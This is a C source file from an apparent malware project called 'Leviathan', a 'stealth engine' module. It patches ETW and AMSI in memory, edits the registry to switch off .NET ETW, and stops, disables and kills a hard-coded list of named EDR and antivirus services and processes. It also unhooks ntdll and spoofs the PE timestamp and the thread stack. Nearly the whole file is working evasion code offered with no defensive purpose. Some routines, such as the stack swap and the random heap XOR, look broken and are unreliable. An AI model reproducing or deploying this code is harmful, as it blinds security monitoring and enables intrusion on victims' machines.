/*
 * LEVIATHAN — STEALTH ENGINE
 * ETW/AMSI bypass, EDR kill, DLL unhook, PE spoof, stack spoof
 */

#include "../include/leviathan.h"

void lv_stealth_init(void) {
    lv_bypass_etw();
    lv_bypass_amsi();
    lv_kill_edr();
    lv_dll_unhook();
    lv_pe_spoof();
}

void lv_bypass_etw(void) {
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    if (!ntdll) ntdll = LoadLibraryA("ntdll.dll");
    if (!ntdll) return;

    u8 *etw = (u8*)GetProcAddress(ntdll, "EtwEventWrite");
    if (etw) {
        DWORD old;
        VirtualProtect(etw, 4, PAGE_EXECUTE_READWRITE, &old);
        etw[0] = 0xC3;
        VirtualProtect(etw, 4, old, &old);
    }

    u8 *etw_full = (u8*)GetProcAddress(ntdll, "EtwEventWriteFull");
    if (etw_full) {
        DWORD old;
        VirtualProtect(etw_full, 4, PAGE_EXECUTE_READWRITE, &old);
        etw_full[0] = 0xC3;
        VirtualProtect(etw_full, 4, old, &old);
    }

    HKEY hk;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE,
        "SOFTWARE\\Microsoft\\.NETFramework", 0, KEY_SET_VALUE, &hk) == ERROR_SUCCESS) {
        DWORD val = 0;
        RegSetValueExA(hk, "ETWEnabled", 0, REG_DWORD, (BYTE*)&val, sizeof(val));
        RegCloseKey(hk);
    }
}

void lv_bypass_amsi(void) {
    HMODULE amsi = LoadLibraryA("amsi.dll");
    if (!amsi) return;

    u8 *scan = (u8*)GetProcAddress(amsi, "AmsiScanBuffer");
    if (scan) {
        DWORD old;
        VirtualProtect(scan, 6, PAGE_EXECUTE_READWRITE, &old);
        scan[0] = 0xB8;
        scan[1] = 0x00;
        scan[2] = 0x00;
        scan[3] = 0x00;
        scan[4] = 0x00;
        scan[5] = 0xC3;
        VirtualProtect(scan, 6, old, &old);
    }
}

void lv_kill_edr(void) {
    const char *edr_services[] = {
        "csagent", "SentinelAgent", "cb", "MsMpEng", "WinDefend",
        "elastic-endpoint", "ntrtscan", "tmlisten", "mcshield",
        "mfevtp", "symantec", "AVP", "vsserv", "bdagent", NULL
    };
    int i;

    SC_HANDLE scm = OpenSCManagerA(NULL, NULL, SC_MANAGER_ALL_ACCESS);
    if (!scm) return;

    for (i = 0; edr_services[i]; i++) {
        SC_HANDLE svc = OpenServiceA(scm, edr_services[i], SERVICE_ALL_ACCESS);
        if (svc) {
            SERVICE_STATUS status;
            ControlService(svc, SERVICE_CONTROL_STOP, &status);
            ChangeServiceConfigA(svc, SERVICE_NO_CHANGE, SERVICE_DISABLED,
                                SERVICE_NO_CHANGE, NULL, NULL, NULL, NULL, NULL, NULL, NULL);
            CloseServiceHandle(svc);
        }
    }
    CloseServiceHandle(scm);

    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap != INVALID_HANDLE_VALUE) {
        PROCESSENTRY32W pe;
        pe.dwSize = sizeof(pe);
        if (Process32FirstW(snap, &pe)) {
            const char *edr_names[] = {
                "csfalcon", "falconhost", "sentinelagent", "cb.exe",
                "MsMpEng", "NisSrv", "elastic-endpoint", "ntrtscan",
                "mcshield", "avp.exe", "vsserv", "bdagent", NULL
            };
            do {
                char name[64];
                wcstombs(name, pe.szExeFile, 64);
                for (i = 0; edr_names[i]; i++) {
                    if (strstr(name, edr_names[i])) {
                        HANDLE h = OpenProcess(PROCESS_TERMINATE, FALSE, pe.th32ProcessID);
                        if (h) { TerminateProcess(h, 0xDEAD); CloseHandle(h); }
                        break;
                    }
                }
            } while (Process32NextW(snap, &pe));
        }
        CloseHandle(snap);
    }
}

void lv_dll_unhook(void) {
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    HANDLE f = CreateFileA("C:\\Windows\\System32\\ntdll.dll",
                           GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (f == INVALID_HANDLE_VALUE) return;

    DWORD sz = GetFileSize(f, NULL);
    u8 *clean = (u8*)HeapAlloc(GetProcessHeap(), 0, sz);
    DWORD read;
    ReadFile(f, clean, sz, &read, NULL);
    CloseHandle(f);

    u8 *base = (u8*)ntdll;
    IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER*)ntdll;
    IMAGE_NT_HEADERS *nt = (IMAGE_NT_HEADERS*)(base + dos->e_lfanew);
    IMAGE_SECTION_HEADER *sec = IMAGE_FIRST_SECTION(nt);
    int i;

    for (i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (memcmp(sec[i].Name, ".text", 5) == 0) {
            DWORD old;
            VirtualProtect(base + sec[i].VirtualAddress, sec[i].Misc.VirtualSize,
                          PAGE_EXECUTE_READWRITE, &old);
            memcpy(base + sec[i].VirtualAddress,
                   clean + sec[i].PointerToRawData,
                   sec[i].Misc.VirtualSize);
            VirtualProtect(base + sec[i].VirtualAddress, sec[i].Misc.VirtualSize,
                          old, &old);
        }
    }
    HeapFree(GetProcessHeap(), 0, clean);
}

void lv_pe_spoof(void) {
    void *base = GetModuleHandleA(NULL);
    IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER*)base;
    IMAGE_NT_HEADERS *nt = (IMAGE_NT_HEADERS*)((u8*)base + dos->e_lfanew);

    DWORD old;
    VirtualProtect(&nt->FileHeader.TimeDateStamp, 4, PAGE_READWRITE, &old);
    nt->FileHeader.TimeDateStamp = 0x5B12D900;
    VirtualProtect(&nt->FileHeader.TimeDateStamp, 4, old, &old);
}

void lv_stack_spoof(void) {
    u8 *fake_stack = (u8*)VirtualAlloc(NULL, 0x10000, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!fake_stack) return;

    u32 i;
    for (i = 0; i < 0x10000; i++)
        fake_stack[i] = (u8)(__rdtsc() & 0xFF);

    CONTEXT ctx;
    ctx.ContextFlags = CONTEXT_ALL;
    GetThreadContext(GetCurrentThread(), &ctx);
    ctx.Rsp = (DWORD64)fake_stack + 0xF000;
    ctx.Rbp = ctx.Rsp;
    SetThreadContext(GetCurrentThread(), &ctx);
}

void lv_heap_encrypt(void) {
    HANDLE heap = GetProcessHeap();
    PROCESS_HEAP_ENTRY entry;
    entry.lpData = NULL;

    HeapLock(heap);
    while (HeapWalk(heap, &entry)) {
        if (entry.wFlags & PROCESS_HEAP_ENTRY_BUSY) {
            DWORD old;
            VirtualProtect(entry.lpData, entry.cbData, PAGE_READWRITE, &old);
            u32 i;
            for (i = 0; i < entry.cbData; i++)
                ((u8*)entry.lpData)[i] ^= (u8)(__rdtsc() & 0xFF);
            VirtualProtect(entry.lpData, entry.cbData, old, &old);
        }
    }
    HeapUnlock(heap);
}
